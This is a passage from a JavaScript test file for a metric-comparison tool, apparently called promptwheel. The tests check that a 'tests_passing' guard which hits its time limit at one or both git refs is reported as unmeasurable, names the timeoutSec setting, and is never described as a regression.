  return { code: human.code, out: human.out, m: JSON.parse(json.out).metrics.find((x) => x.name === 'tests_passing') };
};
test('a counting guard stopped at its time limit at both refs says so, names timeoutSec, and does not say it regressed', () => {
  const r = count28('sleep 2; echo 5\n', 'sleep 2; echo 6\n');
  assert.equal(r.code, 1, 'nothing was measured, so it still fails: ' + r.out);
  assert.equal(r.m.status, 'unmeasurable'); assert.equal(r.m.cause, 'timed-out'); assert.equal(r.m.limitSec, 1); assert.equal(r.m.ran, undefined);
  assert.match(r.out, /"tests_passing" was stopped at its time limit \(1 s\) before it finished, at both refs, so it measured nothing here\. If it needs longer, set "timeoutSec" \(seconds\) on this metric in promptwheel\.config\.json, then check again/);
  assert.match(r.out, /VERDICT: FAIL, a guard was stopped at its time limit and measured nothing/);
  assert.doesNotMatch(r.out, /regressed|loosen that guard/, 'a guard that measured nothing did not regress, and loosening it is the wrong fix');
});
test('a counting guard stopped at its time limit at one ref names that ref', () => {
  const a = count28('sleep 2; echo 5\n', 'echo 6\n');
  assert.equal(a.code, 1, a.out); assert.equal(a.m.status, 'unmeasurable'); assert.equal(a.m.cause, 'timed-out'); assert.equal(a.m.ran, 'head');
  assert.match(a.out, /"tests_passing" was stopped at its time limit \(1 s\) before it finished, at the base ref \(it measured at the head ref\), so it measured nothing here/);
  const b = count28('echo 5\n', 'sleep 2; echo 6\n');
  assert.equal(b.m.cause, 'timed-out'); assert.equal(b.m.ran, 'base');
  assert.match(b.out, /"tests_passing" was stopped at its time limit \(1 s\) before it finished, at the head ref \(it measured at the base ref\), so it measured nothing here/);
  assert.doesNotMatch(`${a.out}${b.out}`, /regressed|loosen that guard/);
});
test('a counting guard whose command fails by itself keeps its words: no time limit is named', () => {
  const r = count28('exit 1\n', 'echo failing; exit 1\n');
  assert.equal(r.code, 1, r.out); assert.equal(r.m.status, 'unmeasurable');
  assert.notEqual(r.m.cause, 'timed-out'); assert.doesNotMatch(r.out, /time limit/);
  assert.match(r.out, /VERDICT: FAIL, a guarded metric regressed \(beyond noise\)/);
});
